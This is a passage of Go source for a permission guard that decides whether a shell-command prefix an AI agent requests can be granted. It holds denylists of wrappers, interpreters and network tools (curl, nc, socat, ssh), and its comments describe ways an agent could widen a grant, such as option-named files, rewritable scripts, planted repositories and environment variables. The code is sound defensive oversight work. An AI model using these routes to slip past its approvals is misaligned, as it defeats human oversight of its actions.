// backslash, and (unless lenient) on an unquoted glob or brace (`*`, `?`, `[`, `{`), which the shell would expand into
// words nobody can see here (a file named `-o`, `{-o,f}`).
func grantWords(s string, lenient bool) ([]string, bool) {
	var words []string
	var b strings.Builder
	var quote rune
	started := false
	rs := []rune(s)
	for i := 0; i < len(rs); i++ {
		r := rs[i]
		switch {
		case quote == '\'':
			if r == '\'' {
				quote = 0
			} else {
				b.WriteRune(r)
			}
		case quote == '"':
			switch {
			case r == '"':
				quote = 0
			case r == '\\':
				if i+1 >= len(rs) || rs[i+1] == '\n' {
					return nil, false // a line continuation joins words the guard would read apart
				}
				if n := rs[i+1]; n == '"' || n == '\\' || n == '`' || n == '$' {
					b.WriteRune(n)
				} else {
					b.WriteRune('\\')
					b.WriteRune(n)
				}
				i++
			default:
				b.WriteRune(r)
			}
		case r == '\'' || r == '"':
			quote, started = r, true
		case r == '$' && i+1 < len(rs) && (rs[i+1] == '\'' || rs[i+1] == '"'):
			return nil, false // $'...' decodes escapes and $"..." translates: not the plain quoted text
		case r == '\\':
			if i+1 >= len(rs) || rs[i+1] == '\n' {
				return nil, false
			}
			i++
			b.WriteRune(rs[i])
			started = true
		case r == ' ' || r == '\t':
			if started {
				words = append(words, b.String())
				b.Reset()
				started = false
			}
		case !lenient && strings.ContainsRune("*?[{", r):
			return nil, false
		default:
			b.WriteRune(r)
			started = true
		}
	}
	if quote != 0 {
		return nil, false
	}
	if started {
		words = append(words, b.String())
	}
	return words, true
}

// assignmentWord: a leading NAME=value the shell treats as an environment assignment, not the program.
var assignmentWord = regexp.MustCompile(`^[A-Za-z_][A-Za-z0-9_]*=`)

// optionTokens: the pieces of an (unquoted) word that a program could read as an option: the word, each part of it
// split at spaces or commas (a quoted `"-a -toolexec=x"`), and what follows each `=` (`GOFLAGS=-toolexec=x`).
func optionTokens(w string) []string {
	var out []string
	for _, f := range strings.FieldsFunc(w, func(r rune) bool { return r == ' ' || r == '\t' || r == ',' }) {
		out = append(out, f)
		for i := 0; i < len(f); i++ {
			if f[i] == '=' && i+1 < len(f) {
				out = append(out, f[i+1:])
			}
		}
	}
	return out
}

// blockedOption: tok is one of names as an option. `--name` matches any abbreviation of a listed name (GNU
// getopt_long and git accept a unique prefix, so `sort --o=/x` is `--output`); `-name` matches exactly (Go's flag
// package, find), with a `test.` prefix allowed (`go test -test.coverprofile=x`).
func blockedOption(tok string, names []string) bool {
	if long, ok := strings.CutPrefix(tok, "--"); ok {
		name, _, _ := strings.Cut(long, "=")
		if n := strings.TrimPrefix(name, "test."); n != "" {
			name = n // `go test --test.gocoverdir=x`
		}
		if name == "" {
			return false
		}
		for _, n := range names {
			if strings.HasPrefix(n, name) {
				return true
			}
		}
		return false
	}
	short, ok := strings.CutPrefix(tok, "-")
	if !ok {
		return false
	}
	name, _, _ := strings.Cut(short, "=")
	name = strings.TrimPrefix(name, "test.")
	for _, n := range names {
		if n == name {
			return true
		}
	}
	return false
}

// programOptions: options, on any program, whose value is a program, command, hook or output file, or that run a
// helper program (`rg --pre`, `rg --search-zip`, `sort --compress-program`, `go test -vettool`, `go test
// -coverprofile`, `git log --output`).
var programOptions = []string{
	"pre", "exec", "execdir", "exec-path", "exec-batch", "toolexec", "compress-program", "use-compress-program",
	"output", "output-file", "output-directory", "outputdir", "command", "cmd", "shell", "editor", "pager", "rsh",
	"plugin", "hook", "search-zip", "hostname-bin", "kubeconfig",
	"vettool", "coverprofile", "cpuprofile", "memprofile", "blockprofile", "mutexprofile", "trace",
}

// shortWriteFlag: per-program short options that write a file or run a program.
var shortWriteFlag = map[string]*regexp.Regexp{
	"sort":   regexp.MustCompile(`^-[A-Za-z]*o`),
	"tree":   regexp.MustCompile(`^-[A-Za-z]*o`),
	"go":     regexp.MustCompile(`^-o`),
	"rg":     regexp.MustCompile(`^-[A-Za-z]*z`), // -z (--search-zip) runs decompressors
	"fd":     regexp.MustCompile(`^-[A-Za-z]*[xX]`),
	"iconv":  regexp.MustCompile(`^-[A-Za-z]*o`),
	"pandoc": regexp.MustCompile(`^-[A-Za-z]*o`),
	"gcc":    regexp.MustCompile(`^-o`),
	"cc":     regexp.MustCompile(`^-o`),
	"clang":  regexp.MustCompile(`^-o`),
	"c++":    regexp.MustCompile(`^-o`),
	"g++":    regexp.MustCompile(`^-o`),
	"ss":     regexp.MustCompile(`^-[A-Za-z]*K`), // -K kills sockets
	"fdfind": regexp.MustCompile(`^-[A-Za-z]*[xX]`),
}

// goBuildOptions: go command flags (and the linker flags nested in -ldflags) that name a program, linker, compiler or
// file that changes what is compiled and run.
var goBuildOptions = []string{
	"ldflags", "gcflags", "asmflags", "gccgoflags", "overlay", "compiler", "pgo", "toolexec", "extld", "extldflags",
	"modfile", "mod", "C", // another go.mod, -mod=mod (fetches modules), -C (runs in another folder)
	"testlogfile", "gocoverdir", "pkgdir", "fuzzcachedir", // write files or pick build and fuzz caches (also -test.X)
}

var (
	gitShortPager  = regexp.MustCompile(`^-[A-Za-z0-9]*O`)
	gitShortUpload = regexp.MustCompile(`^-[A-Za-z0-9]*u`)
	gitShortConfig = regexp.MustCompile(`^-[A-Za-z0-9]*c`)
	// gitFetching: subcommands whose -u is --upload-pack (or that fetch, where a -u is refused to be safe).
	gitFetching = map[string]bool{"clone": true, "fetch": true, "pull": true, "ls-remote": true, "archive": true}
	// gitGlobalWithValue: git's global options that take the next word as their value.
	gitGlobalWithValue = map[string]bool{"-C": true, "-c": true, "--git-dir": true, "--work-tree": true, "--namespace": true,
		"--config-env": true, "--super-prefix": true, "--list-cmds": true, "--attr-source": true, "--exec-path": true}
)

// gitRunsInProject: a git command (words[0] is git) runs in the project's own repository: every global -C leads to
// the project root, and the folder git starts from is inside the project with no repository of its own (a .git, or a
// bare HEAD + objects + refs) between it and the project root, which git's discovery would use (its config can run
// programs).
func gitRunsInProject(place grantPlace, words []string) bool {
	// Where git runs must be known: with no folder, git is not covered.
	dir := place.cwd
	if place.project == "" || dir == "" {
		return false
	}
	root, err := filepath.EvalSymlinks(place.project)
	if err != nil {
		return false
	}
	// No .git at the root: git looks at the root itself and then its parents. A bare repository layout there, before
	// a real .git, is not the project's own repository (an agent could have written one).
	if _, err := os.Lstat(filepath.Join(root, ".git")); err != nil {
		for d := root; ; d = filepath.Dir(d) {
			if _, err := os.Lstat(filepath.Join(d, ".git")); err == nil {
				break
			}
			if bareRepoLayout(d) || filepath.Base(d) == ".git" {
				return false
			}
			if filepath.Dir(d) == d {
				break
			}
		}
	}
	usedC := false
	for i := 1; i < len(words); i++ {
		w := words[i]
		// --git-dir, --work-tree, --namespace, --exec-path (with `=` or a separate value, or shortened): another
		// repository, work tree or program set.
		if strings.HasPrefix(w, "--") && blockedOption(w, gitRepoOptions) {
			return false
		}
		if strings.HasPrefix(w, "-C") {
			if w != "-C" || i+1 >= len(words) {
				return false
			}
			i++
			if v := words[i]; filepath.IsAbs(v) {
				dir = v
			} else {
				dir = filepath.Join(dir, v)
			}
			usedC = true
			continue
		}
		if gitGlobalWithValue[w] {
			i++
			continue
		}
		if !strings.HasPrefix(w, "-") {
			break
		}
	}
	start, err := resolvedOrParent(dir)
	if err != nil {
		return false
	}
	if usedC && start != root {
		return false
	}
	rel, err := filepath.Rel(root, start)
	if err != nil || rel == ".." || strings.HasPrefix(rel, ".."+string(filepath.Separator)) || filepath.IsAbs(rel) {
		return false
	}
	for d := start; d != root && len(d) > len(root); d = filepath.Dir(d) {
		if _, err := os.Lstat(filepath.Join(d, ".git")); err == nil {
			return false
		}
		if bareRepoLayout(d) {
			return false
		}
		if filepath.Base(d) == ".git" {
			return false
		}
	}
	return true
}

// bareRepoLayout: a folder git takes for a bare repository (HEAD, objects/, refs/).
func bareRepoLayout(d string) bool {
	return isFile(filepath.Join(d, "HEAD")) && isDirectory(filepath.Join(d, "objects")) && isDirectory(filepath.Join(d, "refs"))
}

// gitRepoOptions: git's global options that choose another repository, work tree, ref namespace or program set.
var gitRepoOptions = []string{"git-dir", "work-tree", "namespace", "exec-path"}

func isFile(p string) bool {
	info, err := os.Stat(p)
	return err == nil && info.Mode().IsRegular()
}

// gitSubcommand: the subcommand in a git command's words (the first is git itself), after its global options.
func gitSubcommand(words []string) string {
	if i := gitSubcommandAt(words); i > 0 {
		return words[i]
	}
	return ""
}

// gitSubcommandAt: the index in words (words[0] is git) of git's subcommand, or -1.
func gitSubcommandAt(words []string) int {
	for i := 1; i < len(words); i++ {
		w := words[i]
		if gitGlobalWithValue[w] {
			i++
			continue
		}
		if strings.HasPrefix(w, "-") {
			continue
		}
		return i
	}
	return -1
}

// searchFlagsNoValue: per search program, the short options that take no value (a bundle of them, or digits, as
// grep's `-5`, takes none either).
var searchFlagsNoValue = map[string]string{
	"grep": "inrRlLcvwxshHoqFEPIazZTUb", "rg": "inlLcvwxsSHIoqFuUzaPNp", "ag": "ilLcvwsSQuUa", "ack": "iIlLcvwQhHsn",
}

// searchLongNoValue: long options of the search programs that take no value.
var searchLongNoValue = map[string]bool{"line-number": true, "ignore-case": true, "files-with-matches": true,
	"files-without-match": true, "count": true, "invert-match": true, "word-regexp": true, "line-regexp": true,
	"fixed-strings": true, "extended-regexp": true, "perl-regexp": true, "no-messages": true, "no-filename": true,
	"with-filename": true, "only-matching": true, "quiet": true, "silent": true, "recursive": true, "hidden": true,
	"no-ignore": true, "smart-case": true, "case-sensitive": true, "no-heading": true, "heading": true, "literal": true,
	"null": true}

// searchPatternWords: the indexes in args (a search program's arguments, after the program) of the words that are
// its search pattern, not a path: the value of -e/--regexp when one is given, else the first argument that is not an
// option. -f/--file names a file, which stays a path. Every option before it must be known to take no value, and
// none after it may name a pattern or a file; otherwise no word is taken as the pattern (all stay paths), as it is
// for any program that is not a search or a search that takes no pattern (`rg --files`).
func searchPatternWords(prog string, args []string) map[int]bool {
	kind := prog
	switch prog {
	case "egrep", "fgrep", "rgrep":
		kind = "grep"
	case "git":
		at := gitSubcommandAt(append([]string{"git"}, args...))
		if at < 0 || args[at-1] != "grep" {
			return nil
		}
		pats := searchPatternWords("grep", args[at:])
		out := map[int]bool{}
		for i := range pats {
			out[at+i] = true
		}
		return out
	}
	short, ok := searchFlagsNoValue[kind]
	if !ok {
		return nil
	}
	explicit := false
	values := map[int]bool{}
	first := -1
	for i := 0; i < len(args); i++ {
		a := args[i]
		if a == "--" {
			if first < 0 && i+1 < len(args) {
				first = i + 1
			}
			break
		}
		if a == "-" || !strings.HasPrefix(a, "-") {
			if first < 0 {
				first = i
			}
			continue
		}
		if long, ok := strings.CutPrefix(a, "--"); ok {
			name, _, eq := strings.Cut(long, "=")
			switch {
			case kind != "ag" && kind != "ack" && blockedOption(a, []string{"regexp"}):
				explicit = true
				if !eq {
					values[i+1] = true
					i++
				}
			case kind != "ag" && kind != "ack" && blockedOption(a, []string{"file"}):
				explicit = true
				if !eq {
					i++ // the file stays a path
				}
			case eq && !blockedOption(a, []string{"files", "file", "regexp", "type-list"}):
			case searchLongNoValue[name]:
			default:
				return nil // an option that may take the next word as its value
			}
			continue
		}
		letters := a[1:]
		for j, r := range letters {
			if r >= '0' && r <= '9' || strings.ContainsRune(short, r) {
				continue
			}
			if (r == 'e' || r == 'f') && kind != "ag" && kind != "ack" {
				explicit = true
				if j == len(letters)-1 {
					if r == 'e' {
						values[i+1] = true
					}
					i++
				}
				break
			}
			return nil
		}
	}
	if explicit {
		return values
	}
	if first < 0 {
		return nil
	}
	return map[int]bool{first: true}
}

var (
	gitShortArchiveOut = regexp.MustCompile(`^-[A-Za-z0-9]*o`)
	gitShortExec       = regexp.MustCompile(`^-[A-Za-z0-9]*x`)
)

// programLongOptions: per-program options (single dash: exact name; double dash: any abbreviation) that write a
// file or change the system: `openssl -out`, `journalctl --vacuum-size`, `ss --kill`.
var programLongOptions = map[string][]string{
	"openssl":    {"out", "keyout"},
	"journalctl": {"vacuum-size", "vacuum-time", "vacuum-files", "rotate", "flush", "setup-keys", "relinquish-var"},
	"ss":         {"kill"},
}

// gitProgramOptions: git long options whose value is a program to run or that move the repository git trusts
// (`-c` and its short forms are checked separately).
var gitProgramOptions = []string{
	"config", "config-env", "upload-pack", "receive-pack", "exec", "ext-diff", "textconv", "open-files-in-pager",
	"git-dir", "work-tree", "exec-path", "extcmd",
}

var dotDotSegment = regexp.MustCompile(`(^|[/\s"'=:])\.\.($|[/\s"':])`)

// Programs a command-prefix grant may not name in a way that lets them run anything.
var (
	// wrappers run whatever command follows them: refused with any arguments.
	broadWrapper = map[string]bool{
		"env": true, "xargs": true, "sudo": true, "doas": true, "eval": true, "exec": true, "nohup": true, "time": true,
		"timeout": true, "nice": true, "command": true, "builtin": true, "ssh": true, "watch": true, "setsid": true,
		"find": true, "cmd": true, "powershell": true, "pwsh": true, "wsl": true, "start": true,
		"flock": true, "strace": true, "ltrace": true, "script": true, "su": true, "runuser": true, "chroot": true, "unshare": true,
		"nsenter": true, "tmux": true, "screen": true, "parallel": true, "stdbuf": true, "taskset": true, "ionice": true, "rlwrap": true,
		"tar": true, "rsync": true, "sed": true, "awk": true, "gawk": true, "mawk": true, "nawk": true, "perl": true, "ruby": true, "osascript": true, "gdb": true, "lldb": true, "xvfb-run": true, "dbus-launch": true,
	}
	// network transfer programs: they upload local files, read options and URL lists from files and reach any host,
	// so no option list keeps a prefix of them narrow. Refused as prefixes; a grant on file covers only its exact text.
	broadNetwork = map[string]bool{
		"curl": true, "wget": true, "scp": true, "sftp": true, "ftp": true, "lftp": true, "tftp": true, "nc": true,
		"ncat": true, "netcat": true, "socat": true, "telnet": true, "rclone": true, "aria2c": true, "http": true,
		"https": true, "xh": true, // ssh and rsync: broadWrapper
	}
	// interpreters and shells: refused bare or with a flag that takes the code to run (bash -c, node -e); a script or
	// module argument (`bash scripts/deploy.sh`, `python3 -m pytest`) is a specific command and fine.
	broadInterpreter = map[string]bool{
		"sh": true, "bash": true, "zsh": true, "dash": true, "fish": true, "ksh": true, "csh": true, "tcsh": true,
		"python": true, "python2": true, "python3": true, "node": true, "php": true,
		"lua": true, "deno": true, "bun": true, "npx": true, "pnpx": true, "java": true, "rscript": true, "tclsh": true,
		"sqlite3": true, "sqlite": true, "psql": true, "mysql": true, "pwsh-preview": true, "pypy": true,
	}
)

// safeAssignment: environment names a granted prefix may set before its program (LC_* too), and the values they may
// take (or empty): no leading -, no /, no quotes, no $ (LANG=en_US.UTF-8, TZ=UTC). The portal mirrors this regex.
var (
	safeAssignment      = map[string]bool{"LANG": true, "TZ": true, "NO_COLOR": true, "TERM": true, "COLUMNS": true}
	safeAssignmentValue = regexp.MustCompile(`^[A-Za-z0-9_.:@][A-Za-z0-9_.:@-]*$`)
)

// programName: the program a word names, lowercased, without its directory or a .exe.
func programName(w string) string {
	w = strings.ReplaceAll(w, `\`, "/")
	name := strings.ToLower(path.Base(w))
	for _, ext := range []string{".exe", ".cmd", ".bat", ".ps1"} {
		name = strings.TrimSuffix(name, ext)
	}
	// A version on the name is the same program (python3.12, node22, php8.2, perl5.36, node-22).
	if bare := programVersion.ReplaceAllString(name, ""); bare != "" {
		name = bare
	}
	return name
}

// programVersion: a trailing version on a program name, with an optional dash before it.
var programVersion = regexp.MustCompile(`-?[0-9][0-9.]*$`)

// broadSubcommands: programs whose listed subcommands run arbitrary code or containers (`npm run <any script>`,
// `go run ./x`, `docker run`). A bare program is refused too; any other subcommand (`npm test`, `docker ps`) is fine.
var broadSubcommands = map[string]map[string]bool{
	"npm":     {"run": true, "run-script": true, "exec": true, "x": true, "install": true, "i": true, "ci": true, "publish": true, "init": true},
	"pnpm":    {"run": true, "exec": true, "dlx": true, "install": true, "add": true, "i": true},
	"yarn":    {"run": true, "exec": true, "dlx": true, "install": true, "add": true, "global": true},
	"go":      {"run": true, "generate": true, "install": true, "get": true},
	"cargo":   {"run": true, "install": true, "script": true},
	"docker":  {"run": true, "exec": true, "compose": true, "build": true, "cp": true},
	"podman":  {"run": true, "exec": true, "build": true},
	"kubectl": {"exec": true, "run": true, "apply": true, "cp": true, "debug": true, "port-forward": true},
	"pip":     {"install": true, "download": true},
	"pip3":    {"install": true, "download": true},
	"gem":     {"install": true},
	"make":    {},
	"gradle":  {},
	"mvn":     {},
	"busybox": {},
}

// BroadGrantPrefix returns a reason when a command prefix asked for in a consent request is too broad to grant
// (empty when it is fine). It is a denylist, so it errs towards refusing: a bare shell, interpreter, wrapper, build
// tool or `git`; a wrapper with any arguments; a shell or interpreter followed by any option (`bash -lc`, `node -pe`,
// `node --eval=...`; only `python -m module` is let through); `git` with `-c`, `--config-env` or `--exec-path` before
// its subcommand (they run programs named in their value). Name the exact command instead.
func BroadGrantPrefix(prefix string) string {
	// A path tool's folder inside a refused system folder (`Read /proc/self/`, `Read /run/secrets/`), or a home root
	// itself (`Read /root/`), would cover only what read folders refuse.
	if tool, p, ok := strings.Cut(strings.TrimSpace(prefix), " "); ok && pathGrantTools[tool] {
		if grantFolderRefused(p) {
			return "`" + strings.TrimSpace(prefix) + "` is inside a protected system folder; approve single files instead"
		}
		// `Read /`, `Read /home/alice/`: too broad to read as a whole (the read-folder rules).
		if why := readPathTooBroad(strings.TrimSpace(p)); why != "" {
			return "`" + strings.TrimSpace(prefix) + "`: " + why
		}
	}
	// `$HOME/` or `` `id`/ `` expands to anything: the prefix would cover whatever it expands to.
	if strings.ContainsAny(prefix, "$`") {
		return "`" + strings.TrimSpace(prefix) + "` holds `$` or a backquote, which the shell expands; name the command as it is"
	}
	// Quotes and backslashes change the words the shell sees (`'/usr/bin'/`, `"bash" `); the checks below split on
	// spaces only, so such a prefix is not granted.
	if strings.ContainsAny(prefix, "'\"\\") {
		return "`" + strings.TrimSpace(prefix) + "` holds a quote or backslash; name the command without them"
	}
	// A glob or brace expands to file names, and the agent can create a file named like an option (`--pre=x.sh`).
	if strings.ContainsAny(prefix, "*?[{") {
		return "`" + strings.TrimSpace(prefix) + "` holds a glob or brace (* ? [ {), which expands to file names the agent can choose; name the files"
	}
	words := strings.Fields(prefix)
	assigned := false
	for len(words) > 0 && strings.Contains(words[0], "=") && !strings.HasPrefix(words[0], "-") {
		// A leading VAR=value changes how the program runs (LD_PRELOAD, GIT_EXTERNAL_DIFF, GOFLAGS, BASH_ENV): only a
		// few display and locale settings, with plain values, are granted.
		name, value, _ := strings.Cut(words[0], "=")
		if !safeAssignment[name] && !strings.HasPrefix(name, "LC_") || value != "" && !safeAssignmentValue.MatchString(value) {
			return "`" + strings.TrimSpace(prefix) + "` sets " + name + ", which can change what the program runs; only LANG, LC_*, TZ, NO_COLOR, TERM and COLUMNS with plain values (letters, digits, _ . : @ -, not starting with -) are granted"
		}
		words = words[1:] // leading VAR=value assignments
		assigned = true
	}
	all := strings.TrimSpace(prefix)
	if len(words) == 0 {
		if assigned {
			// only assignments: any command could follow them
			return "`" + all + "` would allow any command; name the command too"
		}
		return ""
	}
	prog := programName(words[0])
	why := func() string {
		return "`" + strings.Join(words, " ") + "` would allow any command; name the whole command or script it should run, for example `bash scripts/deploy.sh` or `npm test`"
	}
	if strings.ContainsAny(words[0], "/\\") {
		// A folder (`./scripts/`, `/usr/bin/`) would cover every program in it, and a program named by its path
		// (`./run.sh`) is a file the agent can rewrite in its project and then run under the grant.
		return "`" + all + "` names a program by its path or a folder; the agent could change what runs there, so name a program on the PATH (for example `ls`) or approve the command once"
	}
	switch {
	case broadWrapper[prog]:
		return why()
	case broadNetwork[prog]:
		return "`" + all + "` moves data over the network (uploads, local files, any host); it is not granted as a prefix, so approve the exact command once"
	case (prog == "npm" || prog == "pnpm" || prog == "yarn") && len(words) >= 3 && (words[1] == "run" || words[1] == "run-script") && !strings.HasPrefix(words[2], "-"):
		// a named package script (`npm run lint`) is a specific command
	case broadSubcommands[prog] != nil && (len(words) == 1 || broadSubcommands[prog][words[1]] || strings.HasPrefix(words[1], "-")):
		if prog == "make" || prog == "gradle" || prog == "mvn" || prog == "busybox" {
			if len(words) == 1 {
				return why()
			}
			break
		}
		return why()
	case prog == "git":
		if len(words) == 1 {
			return why()
		}
		for i := 1; i < len(words); i++ {
			w := words[i]
			if w == "-C" {
				// git -C runs in (and with the config of) another folder: only the project itself is granted.
				if i+1 < len(words) && words[i+1] != "." && words[i+1] != "./" {
					return "`" + all + "` runs git in another folder; only `git -C .` (this project) is granted"
				}
				i++
				continue
			}
			if !strings.HasPrefix(w, "-") {
				break
			}
			if strings.HasPrefix(w, "-c") || strings.HasPrefix(w, "--config") || strings.HasPrefix(w, "--") && blockedOption(w, gitRepoOptions) {
				return why()
			}
		}
	case broadInterpreter[prog]:
		if len(words) == 1 {
			return why()
		}
		if strings.HasPrefix(words[1], "-") && !(strings.HasPrefix(prog, "python") && words[1] == "-m" && len(words) > 2) {
			return why()
		}
		// a folder (`bash scripts/`, `python3 tools/`) would run any script the agent writes there: name the script.
		for _, w := range words[1:] {
			if strings.HasSuffix(w, "/") || strings.HasSuffix(w, `\`) {
				return "`" + all + "` names a folder, so it would run any script the agent writes there; name the script itself"
			}
		}
		// A script (`bash scripts/deploy.sh`, `python3 tools/x.py`) is a file the agent can rewrite in its project:
		// approved only as the exact command, like `./run.sh`. A module run (`python3 -m pytest`) stays a prefix.
		if words[1] != "-m" {
			return "`" + all + "` runs a script the agent can rewrite in its project; approve the exact command once"
		}
	}
	return ""
}
